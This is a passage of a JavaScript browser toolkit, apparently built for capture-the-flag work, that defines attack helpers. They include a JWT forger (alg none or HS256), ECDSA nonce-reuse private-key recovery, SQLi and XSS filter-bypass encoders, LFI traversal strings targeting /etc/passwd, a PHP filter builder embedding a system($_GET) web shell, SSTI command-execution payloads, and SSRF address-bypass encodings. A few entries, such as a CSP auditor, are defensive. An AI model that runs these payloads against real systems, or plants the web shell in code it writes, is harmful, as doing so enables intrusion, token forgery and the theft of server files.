      throw new Error("Provide either (n, e1, e2, c1, c2) OR (n, e[, c]).");
    }},
    { id:"crt", cat:"CRYPTO+", name:"CRT Solver (BigInt)", desc:"Lines: a,m (or a mod m). Checks consistency.", fn:function(s){
      var a=0n,m=1n,cnt=0;
      s.split(/\r?\n/).forEach(function(ln){
        var mt=ln.trim().match(/^(-?[0-9a-fx]+)\s*(?:,|mod)\s*([0-9a-fx]+)$/i);
        if(!mt)return;
        var a2=parseBI(mt[1]),m2=parseBI(mt[2]);if(m2<=0n)throw new Error("Modulus must be > 0.");
        var e=egcdBI(m,m2);
        if((a2-a)%e.g!==0n)throw new Error("Inconsistent congruences at line: "+ln);
        var lcm=(m/e.g)*m2,step=(((a2-a)/e.g)*e.x)%(m2/e.g);
        a=((a+m*step)%lcm+lcm)%lcm;m=lcm;cnt++;
      });
      if(!cnt)throw new Error("Provide lines like: 2,3");
      return"x = "+a+" (mod "+m+")\nEquations solved: "+cnt;
    }},
    { id:"pem", cat:"CRYPTO+", name:"PEM / DER ASN.1 Key Viewer", desc:"Paste RSA PUBLIC KEY PEM or Base64/Hex DER.", fn:function(s){
      var raw=s.trim(),buf;
      if(/-----BEGIN/i.test(raw)){buf=b64d(raw.replace(/-----BEGIN[^-]+-----|-----END[^-]+-----/g,""));}
      else if(/^[0-9a-fA-F\s:]+$/.test(raw)&&raw.replace(/[\s:]/g,"").length%2===0)buf=hex2b(raw);
      else buf=b64d(raw);
      var ints=[];
      function walk(off,end,depth){
        while(off<end){
          var tag=buf[off++];if(off>=end)break;
          var len=buf[off++];
          if(len&0x80){var nb=len&0x7f;len=0;for(var i=0;i<nb;i++)len=(len<<8)|buf[off++];}
          var valEnd=off+len;
          if(valEnd>end)break;
          if(tag===0x30||tag===0x31)walk(off,valEnd,depth+1);
          else if(tag===0x03){walk(off+1,valEnd,depth+1);}
          else if(tag===0x02){
            var hx=b2hex(buf.slice(off,valEnd));
            ints.push(BigInt("0x"+(hx||"0")));
          }
          off=valEnd;
        }
      }
      walk(0,buf.length,0);
      if(ints.length<2)throw new Error("Could not extract RSA integers (n, e).");
      var n=ints[0],e=ints[1],bits=n.toString(2).length;
      var notes=[];if(bits<=1024)notes.push("WEAK modulus size ("+bits+" bits <= 1024)");if(e===3n)notes.push("Small exponent e=3 (check cube-root/Hastad)");
      return["DER Bytes : "+buf.length,"Modulus n : "+bits+" bits","n (dec)   : "+n,"n (hex)   : 0x"+n.toString(16),"e         : "+e,notes.length?("NOTES     : "+notes.join(" | ")):"NOTES     : Standard RSA params"].join("\n");
    }},
    { id:"jwtf", cat:"CRYPTO+", name:"JWT Forger (none / HS256)", desc:"Input: JWT or JSON payload. Key: none OR hs256:SECRET.", keyLabel:"Mode (none | hs256:SECRET)", keyDef:"none", fn:function(s,k){
      var raw=s.trim(),hdr={alg:"none",typ:"JWT"},pay;
      if(raw.split(".").length>=2&&!/^\{/.test(raw)){
        var p=raw.split(".");hdr=JSON.parse(toS(b64d(p[0])));pay=JSON.parse(toS(b64d(p[1])));
      }else if(raw.indexOf("\n---\n")>=0){
        var sp=raw.split("\n---\n");hdr=JSON.parse(sp[0]);pay=JSON.parse(sp[1]);
      }else pay=JSON.parse(raw);
      var mode=(k||"none").trim();
      if(/^none$/i.test(mode)){
        hdr.alg="none";
        return b64eU(toB(JSON.stringify(hdr)))+"."+b64eU(toB(JSON.stringify(pay)))+".";
      }
      if(/^hs256:/i.test(mode)){
        var sec=mode.slice(6);hdr.alg="HS256";
        var body=b64eU(toB(JSON.stringify(hdr)))+"."+b64eU(toB(JSON.stringify(pay)));
        return body+"."+b64eU(hmac256B(toB(sec),toB(body)));
      }
      throw new Error("Key must be 'none' or 'hs256:YOUR_SECRET'.");
    }},
    { id:"ecdsa", cat:"CRYPTO+", name:"ECDSA Nonce-Reuse Solver", desc:"Lines: n=, r=, s1=, s2=, z1=, z2= (dec or 0x).", fn:function(s){
      var v={};s.split(/\r?\n/).forEach(function(ln){var m=ln.match(/^\s*(n|r|s1|s2|z1|z2)\s*[:=]\s*([0-9a-fx]+)\s*$/i);if(m)v[m[1].toLowerCase()]=parseBI(m[2]);});
      if(!v.n||!v.r||!v.s1||!v.s2||v.z1===undefined||v.z2===undefined)throw new Error("Need n, r, s1, s2, z1, z2.");
      var n=v.n,k=(((v.z1-v.z2)%n+n)*modInvBI(v.s1-v.s2,n))%n;
      var d=(((v.s1*k-v.z1)%n+n)*modInvBI(v.r,n))%n;
      var kn=(((v.z1-v.z2)%n+n)*modInvBI(v.s1+v.s2,n))%n;
      var dn=(((v.s1*kn-v.z1)%n+n)*modInvBI(v.r,n))%n;
      return["PRIMARY (s1 - s2):","  k = "+k,"  d = "+d+" (0x"+d.toString(16)+")","","ALT SIGN FLIP (s1 + s2):","  k = "+kn,"  d = "+dn+" (0x"+dn.toString(16)+")"].join("\n");
    }},
    { id:"dhbsgs", cat:"CRYPTO+", name:"DH & BSGS Discrete Log", desc:"DH: p,g,a[,b,B] | BSGS (g^x=h mod p): p,g,h", fn:function(s){
      var v={};s.split(/\r?\n/).forEach(function(ln){var m=ln.match(/^\s*([pgabhAB])\s*[:=]\s*([0-9a-fx]+)\s*$/);if(m)v[m[1]]=parseBI(m[2]);});
      if(!v.p||!v.g)throw new Error("Need p= and g=.");
      var out=[];
      if(v.a!==undefined){
        out.push("A = g^a mod p = "+modPowBI(v.g,v.a,v.p));
        if(v.B!==undefined)out.push("shared (B^a mod p) = "+modPowBI(v.B,v.a,v.p));
        if(v.b!==undefined){out.push("B = g^b mod p = "+modPowBI(v.g,v.b,v.p));out.push("shared (g^(ab) mod p) = "+modPowBI(v.g,v.a*v.b,v.p));}
      }
      if(v.h!==undefined){
        var p=v.p,g=v.g,h=v.h%p,m=bigSqrt(p)+1n;
        if(m>200000n)throw new Error("BSGS table exceeds 200,000 cap (p too large for browser).");
        var tbl={},cur=1n;
        for(var j=0n;j<m;j++){tbl[cur.toString()]=j;cur=(cur*g)%p;}
        var inv=modPowBI(modInvBI(g,p),m,p),gamma=h,found=null;
        for(var i=0n;i<=m;i++){
          var key=gamma.toString();
          if(tbl[key]!==undefined){found=i*m+tbl[key];break;}
          gamma=(gamma*inv)%p;
        }
        out.push(found!==null?("BSGS solved: x = "+found+" (verify g^x mod p = "+modPowBI(g,found,p)+")"):"BSGS: no solution found.");
      }
      return out.length?out.join("\n"):"Add a= / b= / B= (for DH) or h= (for BSGS).";
    }},
    { id:"nmath", cat:"CRYPTO+", name:"Primality, Factor & Phi(n)", desc:"Miller-Rabin + Pollard Rho + Euler phi(n).", fn:function(s){
      var n=parseBI(s),pr=isPrimeBI(n),fac=factorBI(n,200000),ks=Object.keys(fac.map).sort(function(a,b){return BigInt(a)<BigInt(b)?-1:1;});
      var phi=1n,divs=1n;
      ks.forEach(function(k){var pk=BigInt(k),e=fac.map[k];phi*=(pk-1n)*(pk**BigInt(e-1));divs*=BigInt(e+1);});
      return["n        : "+n+" ("+n.toString(2).length+" bits)","Prime?   : "+(pr?"YES (Miller-Rabin strong probable/exact)":"NO"),
        "Factors  : "+(ks.map(function(k){return fac.map[k]>1?(k+"^"+fac.map[k]):k;}).join(" * ")||"(none)")+(fac.rem.length?" * [unfactored: "+fac.rem.join(",")+"]":""),
        "phi(n)   : "+(fac.rem.length?"(incomplete)":phi.toString()),
        "Divisors : "+(fac.rem.length?"(incomplete)":divs.toString())].join("\n");
    }},
    { id:"chk16", cat:"CRYPTO+", name:"CRC16 / Fletcher-16 / Luhn", desc:"CCITT-FALSE, XMODEM, Modbus, Fletcher-16 & Luhn.", fn:function(s){
      var b=toB(s);
      function crc16(init,poly,ref){
        var c=init;
        for(var i=0;i<b.length;i++){
          if(ref){c^=b[i];for(var j=0;j<8;j++)c=(c&1)?((c>>>1)^poly):(c>>>1);}
          else{c^=b[i]<<8;for(var k=0;k<8;k++)c=(c&0x8000)?(((c<<1)^poly)&0xffff):((c<<1)&0xffff);}
        }
        return "0x"+("0000"+(c&0xffff).toString(16)).slice(-4).toUpperCase();
      }
      var s1=0,s2=0;for(var i=0;i<b.length;i++){s1=(s1+b[i])%255;s2=(s2+s1)%255;}
      var fl="0x"+("0000"+((s2<<8)|s1).toString(16)).slice(-4).toUpperCase();
      var digs=s.replace(/[\s-]/g,""),luhn="N/A (not numeric)";
      if(/^\d+$/.test(digs)){
        var sum=0,alt=false;
        for(var j=digs.length-1;j>=0;j--){var d=Number(digs[j]);if(alt){d*=2;if(d>9)d-=9;}sum+=d;alt=!alt;}
        var sumNext=0,alt2=true;
        for(var r=digs.length-1;r>=0;r--){var d2=Number(digs[r]);if(alt2){d2*=2;if(d2>9)d2-=9;}sumNext+=d2;alt2=!alt2;}
        luhn=(sum%10===0?"VALID":"INVALID")+" (next check digit: "+((10-(sumNext%10))%10)+")";
      }
      return["CRC16-CCITT (FALSE): "+crc16(0xffff,0x1021,false),
        "CRC16-XMODEM       : "+crc16(0x0000,0x1021,false),
        "CRC16-MODBUS       : "+crc16(0xffff,0xa001,true),
        "Fletcher-16        : "+fl,
        "Luhn check         : "+luhn].join("\n");
    }},

    /* D. WEB EXPLOITATION & HTTP WORKBENCH (37-48) */
    { id:"sqlib", cat:"WEB / EXPLOIT", name:"SQLi Bypass Encoder", desc:"Comments, case-mix, hex, CHAR(), whitespace.", fn:function(s){
      var b=toB(s),hx="0x"+b2hex(b);
      var decs=Array.from(b);
      var mixed=s.split("").map(function(c,i){return i%2?c.toLowerCase():c.toUpperCase();}).join("");
      return["INLINE COMMENT : "+s.replace(/\s+/g,"/**/"),
        "MYSQL VERSION  : /*!50000"+s+"*/",
        "TAB SPACE      : "+s.replace(/\s+/g,"%09"),
        "CASE MIX       : "+mixed,
        "HEX LITERAL    : "+hx,
        "MYSQL CHAR()   : CHAR("+decs.join(",")+")",
        "PGSQL CHR()    : "+decs.map(function(x){return"CHR("+x+")";}).join("||"),
        "MSSQL CHAR()   : "+decs.map(function(x){return"CHAR("+x+")";}).join("+")].join("\n");
    }},
    { id:"xsse", cat:"WEB / EXPLOIT", name:"XSS Context Encoder", desc:"HTML, JS, fromCharCode, data URI & double-URL.", fn:function(s){
      var b=toB(s),cc=Array.from(s,function(c){return c.charCodeAt(0);}).join(",");
      var ent=Array.from(s,function(c){return"&#"+c.codePointAt(0)+";";}).join("");
      var jsH=Array.from(b,function(x){return"\\x"+("0"+x.toString(16)).slice(-2);}).join("");
      var uni=Array.from(s,function(c){return"\\u"+("0000"+c.charCodeAt(0).toString(16)).slice(-4);}).join("");
      var b64=btoa(Array.from(b,function(x){return String.fromCharCode(x);}).join(""));
      return["HTML ESCAPED  : "+s.replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;").replace(/'/g,"&#39;"),
        "HTML ENTITIES : "+ent,
        "JS \\xXX       : "+jsH,
        "JS \\uXXXX     : "+uni,
        "CHARCODE      : String.fromCharCode("+cc+")",
        "DATA URI B64  : data:text/html;base64,"+b64,
        "DOUBLE URL    : "+encodeURIComponent(encodeURIComponent(s))].join("\n");
    }},
    { id:"ssti", cat:"WEB / EXPLOIT", name:"SSTI Fingerprint Guide", desc:"Paste probe result (49, 7777777) or engine name.", fn:function(s){
      var q=s.trim().toLowerCase();
      var db=[
        "DECISION FLOW (classic polyglot: ${7*7}<%={{7*7}}#{7*7}):",
        "1) {{7*7}} -> 49 :",
        "   - Try {{7*'7'}} -> '7777777'  => Jinja2 (Python)",
        "   - Try {{7*'7'}} -> '49'       => Twig (PHP)",
        "   - Try {{self._TemplateReference__context}} => Jinja2",
        "   - Try {{_self.env.registerUndefinedFilterCallback}} => Twig 1.x",
        "2) ${7*7} -> 49  : FreeMarker / Velocity / Java EL / Thymeleaf / Pug",
        "3) #{7*7} -> 49  : Ruby (Slim/Pug alt) / Java Expression Language",
        "4) <%= 7*7 %> -> 49 : ERB (Ruby) / EJS (Node.js)",
        "5) {7*7} -> 49   : Smarty (PHP)",
        "6) {{constructor.constructor('return 1')()}} : AngularJS / Nunjucks / Handlebars",
        "",
        "SAFE VERIFY NOTES (authorized CTFs):",
        "- Jinja2  : {{config}}  |  {{cycler.__init__.__globals__.os}}",
        "- Twig    : {{['id']|filter('system')}}",
        "- FreeMkr : <#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
        "- ERB     : <%= `id` %>",
        "- EJS     : <%= process.mainModule.require('child_process').execSync('id') %>"
      ];
      if(!q)return db.join("\n");
      var hits=db.filter(function(ln){return ln.toLowerCase().indexOf(q)>=0;});
      return(hits.length?("MATCHING LINES:\n"+hits.join("\n")+"\n\n---\n"):"")+db.join("\n");
    }},
    { id:"lfib", cat:"WEB / EXPLOIT", name:"LFI Traversal Variants", desc:"Path in input (default /etc/passwd), key=depth.", keyLabel:"Traversal depth", keyDef:"6", fn:function(s,k){
      var d=Math.max(1,Math.min(16,parseInt(k,10)||6)),tgt=s.trim().replace(/^\/+/,"")||"etc/passwd";
      return["STANDARD   : "+"../".repeat(d)+tgt,
        "NESTED     : "+"....//".repeat(d)+tgt,
        "ALT NEST   : "+"..././".repeat(d)+tgt,
        "BACKSLASH  : "+"..\\".repeat(d)+tgt.replace(/\//g,"\\"),
        "URL ENC    : "+"%2e%2e%2f".repeat(d)+tgt,
        "DOUBLE URL : "+"%252e%252e%252f".repeat(d)+tgt,
        "OVERLONG   : "+"%c0%ae%c0%ae%c0%af".repeat(d)+tgt,
        "NULL BYTE  : "+"../".repeat(d)+tgt+"%00"].join("\n");
    }},
    { id:"phpf", cat:"WEB / EXPLOIT", name:"PHP Filter Wrapper Builder", desc:"Input target PHP file (e.g. flag.php).", fn:function(s){
      var f=s.trim()||"index.php",b64=btoa("<?php system($_GET['c']); ?>");
      return["BASE64    : php://filter/convert.base64-encode/resource="+f,
        "ZLIB+B64  : php://filter/zlib.deflate|convert.base64-encode/resource="+f,
        "ROT13     : php://filter/read=string.rot13/resource="+f,
        "UTF16LE   : php://filter/convert.iconv.UTF-8.UTF-16LE/resource="+f,
        "HEX/UCS4  : php://filter/convert.iconv.UCS-4*.UCS-4BE/resource="+f,
        "DATA URI  : data://text/plain;base64,"+b64,
        "PHP INPUT : php://input  (POST body executes PHP if allow_url_include=On)"].join("\n");
    }},
    { id:"ssrfip", cat:"WEB / EXPLOIT", name:"SSRF Alternative IP Encoder", desc:"Convert IPv4 (e.g. 127.0.0.1) to bypass formats.", fn:function(s){
      var p=s.trim().split(".");if(p.length!==4)throw new Error("Enter IPv4 address.");
      var n=p.map(function(x){var v=Number(x);if(!/^\d+$/.test(x)||v<0||v>255)throw new Error("Bad octet.");return v;});
      var dw=(((n[0]<<24)|(n[1]<<16)|(n[2]<<8)|n[3])>>>0);
      var h2=function(x){return"0x"+("0"+x.toString(16)).slice(-2);};
      var o3=function(x){return"0"+("00"+x.toString(8)).slice(-3);};
      var last=n[1]===0&&n[2]===0?(n[0]+"."+n[3]):(n[0]+"."+n[1]+"."+((n[2]<<8)|n[3]));
      return["DWORD DEC   : http://"+dw,
        "DWORD HEX   : http://0x"+("00000000"+dw.toString(16)).slice(-8),
        "DWORD OCT   : http://0"+dw.toString(8),
        "DOTTED HEX  : http://"+n.map(h2).join("."),
        "DOTTED OCT  : http://"+n.map(o3).join("."),
        "SHORT FORM  : http://"+last,
        "IPv6 MAPPED : http://[::ffff:"+n.join(".")+"]",
        "IPv6 HEX    : http://[::ffff:"+("0000"+((n[0]<<8)|n[1]).toString(16)).slice(-4)+":"+("0000"+((n[2]<<8)|n[3]).toString(16)).slice(-4)+"]",
        "DNS WILDCARD: http://"+n.join(".")+".nip.io"].join("\n");
    }},
    { id:"csp", cat:"WEB / EXPLOIT", name:"CSP Header Auditor", desc:"Paste Content-Security-Policy header value.", fn:function(s){
      var raw=s.trim().replace(/^content-security-policy\s*:\s*/i,""),dirs={},flags=[];
      raw.split(";").forEach(function(p){
        var t=p.trim().split(/\s+/);if(!t[0])return;
        dirs[t[0].toLowerCase()]=t.slice(1);
      });
      var sc=dirs["script-src"]||dirs["default-src"]||[];
      if(!dirs["default-src"])flags.push("WARN: Missing default-src fallback.");
      if(!dirs["object-src"])flags.push("WARN: Missing object-src 'none' (Flash/object gadgets).");
      if(!dirs["base-uri"])flags.push("WARN: Missing base-uri 'none' (base tag injection).");
      if(!dirs["frame-ancestors"])flags.push("INFO: No frame-ancestors (possible clickjacking).");
      if(sc.indexOf("'unsafe-inline'")>=0&&!sc.some(function(x){return/^'(?:nonce|sha\d+)-/.test(x);}))flags.push("HIGH: script-src allows 'unsafe-inline' with no nonce/hash!");
      if(sc.indexOf("'unsafe-eval'")>=0)flags.push("HIGH: script-src allows 'unsafe-eval'.");
      if(sc.indexOf("*")>=0)flags.push("HIGH: Wildcard * in script-src.");
      if(sc.indexOf("data:")>=0||sc.indexOf("blob:")>=0)flags.push("HIGH: data:/blob: allowed in script-src.");
      var risky=["googleapis.com","cdnjs.cloudflare.com","jsdelivr.net","unpkg.com","cloudflare.com","gstatic.com","raw.githubusercontent.com"];
      sc.forEach(function(src){risky.forEach(function(rk){if(src.indexOf(rk)>=0)flags.push("INFO: Check JSONP/Angular gadgets on "+src);});});
      var out=["DIRECTIVES:"];Object.keys(dirs).forEach(function(k){out.push("  "+k+": "+dirs[k].join(" "));});
      out.push("","FINDINGS ("+flags.length+"):");
      return out.concat(flags.length?flags.map(function(f){return"- "+f;}):["- No obvious high-risk directives spotted."]).join("\n");
    }},
    { id:"httpcrlf", cat:"WEB / EXPLOIT", name:"Raw HTTP & CRLF Inspector", desc:"Checks CRLF vs LF, Content-Length & TE conflicts.", fn:function(s){
      var hasCRLF=s.indexOf("\r\n")>=0,bareLF=/(^|[^\r])\n/.test(s);
      var sepIdx=s.indexOf("\r\n\r\n"),sepLen=4;
      if(sepIdx<0){sepIdx=s.indexOf("\n\n");sepLen=2;}
      var head=sepIdx>=0?s.slice(0,sepIdx):s,body=sepIdx>=0?s.slice(sepIdx+sepLen):"";
      var bodyLen=toB(body).length,hdrs={},dups=[],clVals=[],teVals=[];
      head.split(/\r?\n/).slice(1).forEach(function(ln){
        var i=ln.indexOf(":");if(i<1)return;
        var k=ln.slice(0,i).trim().toLowerCase(),v=ln.slice(i+1).trim();
        if(hdrs[k])dups.push(k);hdrs[k]=v;
        if(k==="content-length")clVals.push(v);
        if(k==="transfer-encoding")teVals.push(v);
      });
      var warn=[];
      if(bareLF)warn.push("WARN: Bare LF detected (some proxies normalize / desync).");
      if(clVals.length>1)warn.push("HIGH: Multiple Content-Length headers ("+clVals.join(", ")+").");
      if(clVals.length&&teVals.length)warn.push("HIGH: Both Content-Length and Transfer-Encoding present (CL.TE / TE.CL risk!).");
      if(clVals.length&&Number(clVals[0])!==bodyLen)warn.push("MISMATCH: Declared CL="+clVals[0]+" vs actual UTF-8 body="+bodyLen+" bytes.");
      return["Line endings : "+(hasCRLF?"CRLF":"LF")+(bareLF?" (mixed bare LF!)":""),
        "Body bytes   : "+bodyLen,
        "Headers      : "+Object.keys(hdrs).length+(dups.length?" | Duplicates: "+dups.join(", "):""),
        "WARNINGS     : "+(warn.length?"\n  - "+warn.join("\n  - "):"None"),
        "",
        "VISIBLE HEAD:\n"+head.replace(/\r/g,"[CR]").replace(/\n/g,"[LF]\n")].join("\n");
    }},
    { id:"sessent", cat:"WEB / EXPLOIT", name:"Cookie / Session Entropy", desc:"Paste 1 or more tokens (one per line).", fn:function(s){
      var toks=s.split(/\r?\n/).map(function(x){return x.trim();}).filter(Boolean);
      if(!toks.length)throw new Error("Paste at least one token.");
      function ent(str){
        var f={};for(var i=0;i<str.length;i++)f[str[i]]=(f[str[i]]||0)+1;
        var e=0;Object.keys(f).forEach(function(k){var p=f[k]/str.length;e-=p*Math.log2(p);});
        return e;
      }
      var lines=toks.map(function(t,idx){
        var e=ent(t),cls=[];
        if(/^[0-9]+$/.test(t))cls.push("decimal");
        else if(/^[0-9a-fA-F]+$/.test(t))cls.push("hex");
        else if(/^[A-Za-z0-9+/_-]+=*$/.test(t))cls.push("b64-like");
        if(t.split(".").length===3)cls.push("JWT/signed-3-part");
        if(/1[678]\d{8}/.test(t))cls.push("contains Unix timestamp!");
        var bits=(e*t.length).toFixed(1);
        return"#"+(idx+1)+" len="+t.length+" H="+e.toFixed(2)+"/char (~"+bits+" bits) ["+(cls.join(", ")||"mixed")+"]";
      });
      if(toks.length>1&&toks.every(function(t){return/^[0-9a-fA-F]+$/.test(t)||/^\d+$/.test(t);})){
        var base=/^\d+$/.test(toks[0])?10:16,deltas=[];
        for(var i=1;i<toks.length;i++)deltas.push((BigInt(base===16?"0x"+toks[i]:toks[i])-BigInt(base===16?"0x"+toks[i-1]:toks[i-1])).toString());
        lines.push("","SEQUENTIAL DELTAS: "+deltas.join(", "));
      }
      return lines.join("\n");
    }},
    { id:"flask", cat:"WEB / EXPLOIT", name:"Flask Cookie Decoder", desc:"Offline decode Flask itsdangerous (.eJw...) cookies.", fn:function(s){
      var tok=s.trim(),compressed=false;
      if(tok[0]==="."){compressed=true;tok=tok.slice(1);}
      var parts=tok.split(".");if(parts.length<2)throw new Error("Expected payload.timestamp[.sig]");
      var raw=b64d(parts[0]),pay=compressed?toS(zlibInflate(raw)):toS(raw);
      try{pay=JSON.stringify(JSON.parse(pay),null,2);}catch(e){}
      var tsNote="";
      try{
        var tb=b64d(parts[1]);
        if(tb.length===4){var sec=((tb[0]<<24)|(tb[1]<<16)|(tb[2]<<8)|tb[3])>>>0;tsNote=sec+" -> "+new Date(sec*1000).toISOString()+" (Flask >=1.x epoch offset +1293840000 possible: "+new Date((sec+1293840000)*1000).toISOString()+")";}
      }catch(e){}
      return["COMPRESSED : "+(compressed?"YES (zlib inflated offline)":"NO"),
        "TIMESTAMP  : "+(tsNote||parts[1]),
        "SIGNATURE  : "+(parts[2]||"(none)"),
        "",
        "PAYLOAD:\n"+pay].join("\n");
    }},
    { id:"gql", cat:"WEB / EXPLOIT", name:"GraphQL Introspection Gen", desc:"Key: blank=query, compact=JSON body, url=GET param.", keyLabel:"Format (blank | compact | url)", keyDef:"", fn:function(s,k){
      var q="query IntrospectionQuery {\n  __schema {\n    queryType { name }\n    mutationType { name }\n    types {\n      kind\n      name\n      fields { name args { name type { name kind } } type { name kind ofType { name kind } } }\n    }\n  }\n}";
      var mode=(k||"").trim().toLowerCase(),flat=q.replace(/\s+/g," ").trim();
      if(mode==="compact")return JSON.stringify({query:flat});
      if(mode==="url")return"?query="+encodeURIComponent(flat);
      return q+"\n\n--- JSON POST BODY ---\n"+JSON.stringify({query:flat});
    }},
    { id:"curlpy", cat:"WEB / EXPLOIT", name:"curl / Python requests Conv", desc:"Auto-detects direction (paste curl OR requests.X).", fn:function(s){
      var raw=s.trim();
      if(/^curl\b/i.test(raw)){
        var tk=shellTokenize(raw),url="",method="GET",hdrs={},data=null,cookies=null,auth=null,verify=true,redir=false;
        for(var i=1;i<tk.length;i++){
          var a=tk[i];
          if(a==="-X"||a==="--request")method=tk[++i].toUpperCase();
          else if(a==="-H"||a==="--header"){var hv=tk[++i],ci=hv.indexOf(":");if(ci>0)hdrs[hv.slice(0,ci).trim()]=hv.slice(ci+1).trim();}
          else if(a==="-d"||a==="--data"||a==="--data-raw"||a==="--data-binary"||a==="--json"){data=tk[++i];if(method==="GET")method="POST";if(a==="--json")hdrs["Content-Type"]="application/json";}
          else if(a==="-b"||a==="--cookie")cookies=tk[++i];
          else if(a==="-u"||a==="--user")auth=tk[++i];
          else if(a==="-k"||a==="--insecure")verify=false;
          else if(a==="-L"||a==="--location")redir=true;
          else if(/^https?:\/\//i.test(a))url=a;
        }
        var ln=["import requests","",("url = "+JSON.stringify(url))];
        if(Object.keys(hdrs).length)ln.push("headers = "+JSON.stringify(hdrs,null,2));
        if(cookies){var ck={};cookies.split(";").forEach(function(p){var j=p.indexOf("=");if(j>0)ck[p.slice(0,j).trim()]=p.slice(j+1).trim();});ln.push("cookies = "+JSON.stringify(ck,null,2));}
        if(data!==null)ln.push("data = "+JSON.stringify(data));
        var args=["url"];
        if(Object.keys(hdrs).length)args.push("headers=headers");
        if(cookies)args.push("cookies=cookies");
        if(data!==null)args.push("data=data");
        if(auth){var ap=auth.split(":");args.push("auth=("+JSON.stringify(ap[0])+","+JSON.stringify(ap.slice(1).join(":"))+")");}
        if(!verify)args.push("verify=False");
        if(redir)args.push("allow_redirects=True");
        ln.push("","r = requests."+method.toLowerCase()+"("+args.join(", ")+")","print(r.status_code, r.text)");
        return ln.join("\n");
      }
      if(/requests\./i.test(raw)){
        var mm=raw.match(/requests\.(get|post|put|delete|patch|head|options)\s*\(/i),mt=mm?mm[1].toUpperCase():"GET";
        var um=raw.match(/['"](https?:\/\/[^'"]+)['"]/i),u=um?um[1]:"http://TARGET";
        var cmd=["curl -X "+mt,'  "'+u+'"'];
        var hm=raw.match(/headers\s*=\s*(\{[\s\S]*?\})/);
        if(hm)try{var h=JSON.parse(hm[1].replace(/'/g,'"'));Object.keys(h).forEach(function(k){cmd.push('  -H "'+k+": "+h[k]+'"');});}catch(e){}
        var dm=raw.match(/data\s*=\s*(['"])([\s\S]*?)\1/);
        if(dm)cmd.push("  -d '"+dm[2]+"'");
        if(/verify\s*=\s*False/i.test(raw))cmd.push("  -k");
        return cmd.join(" \\\n");
      }
      throw new Error("Paste either a 'curl ...' command or Python 'requests.get/post(...)' snippet.");
    }},

    /* E. PWN CYCLIC HELPERS (49-50) */
    { id:"cycgen", cat:"RE / PWN+", name:"Cyclic Pattern Generator", desc:"Input: byte length (e.g. 200). Key: msf | pwntools.", keyLabel:"Style (msf | pwntools)", keyDef:"msf", fn:function(s,k){
      var n=Math.max(4,Math.min(20280,parseInt(s.trim(),10)||200));
      return(k||"msf").trim().toLowerCase()==="pwntools"?cyclicPwn(n):cyclicMsf(n);
    }},
    { id:"cycoff", cat:"RE / PWN+", name:"Cyclic Offset Finder", desc:"Paste EIP/RIP hex (0x41326141) or 4+ ASCII bytes.", fn:function(s){
      var raw=s.trim(),ascii="",le="",be="";
      if(/^0x[0-9a-fA-F]+$/i.test(raw)){
        var hx=raw.slice(2);if(hx.length%2)hx="0"+hx;
        var bytes=hex2b(hx);
        be=toS(bytes);le=toS(bytes.slice().reverse());
      }else{
        ascii=raw;le=raw;be=raw.split("").reverse().join("");
      }
      var msf=cyclicMsf(20280),pwn=cyclicPwn(20280),out=[];
      [["MSF (Aa0...)",msf],["pwntools (aaaa...)",pwn]].forEach(function(pair){
        var name=pair[0],pat=pair[1];
        var il=le?pat.indexOf(le):-1,ib=be&&be!==le?pat.indexOf(be):-1,ia=ascii?pat.indexOf(ascii):-1;
        if(il>=0)out.push(name+" [LE \""+le+"\"] -> offset "+il);
        if(ib>=0)out.push(name+" [BE \""+be+"\"] -> offset "+ib);
        if(ia>=0&&ia!==il&&ia!==ib)out.push(name+" [ASCII] -> offset "+ia);
      });
      return out.length?out.join("\n"):"Pattern not found in 20,280-byte MSF or pwntools De Bruijn sequence.";
    }}
  ];

  window.BS_ARSENAL_EXT = (window.BS_ARSENAL_EXT || []).concat(EXT1);
})();